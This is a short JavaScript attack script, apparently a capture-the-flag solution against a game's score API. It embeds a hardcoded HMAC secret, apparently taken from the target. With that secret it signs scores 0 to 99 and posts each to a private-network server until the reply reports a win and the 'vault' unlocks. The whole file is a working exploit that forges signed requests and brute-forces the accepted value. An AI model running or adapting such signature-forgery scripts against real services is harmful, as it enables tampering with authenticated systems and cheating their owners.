const crypto = require("crypto");

const SCORE_SECRET = "yeti-loves-round-numbers";
const ipaddr = "http://10.128.136.52:31337";

async function main() {
    for (let score = 0; score < 100; score++) {

        // Generate HMAC-SHA256 signature
        const sig = crypto
            .createHmac("sha256", SCORE_SECRET)
            .update(String(score))
            .digest("hex");

        // Submit score
        const response = await fetch(`${ipaddr}/api/score`, {
            method: "POST",
            headers: {
                "Content-Type": "application/json"
            },
            body: JSON.stringify({
                score: score,
                sig: sig
            })
        });

        const data = await response.json();

        console.log(`Score: ${score}`, data);

        if (data.won) {
            console.log("[+] Vault unlocked!");
            break;
        }
    }
}

main().catch(console.error);
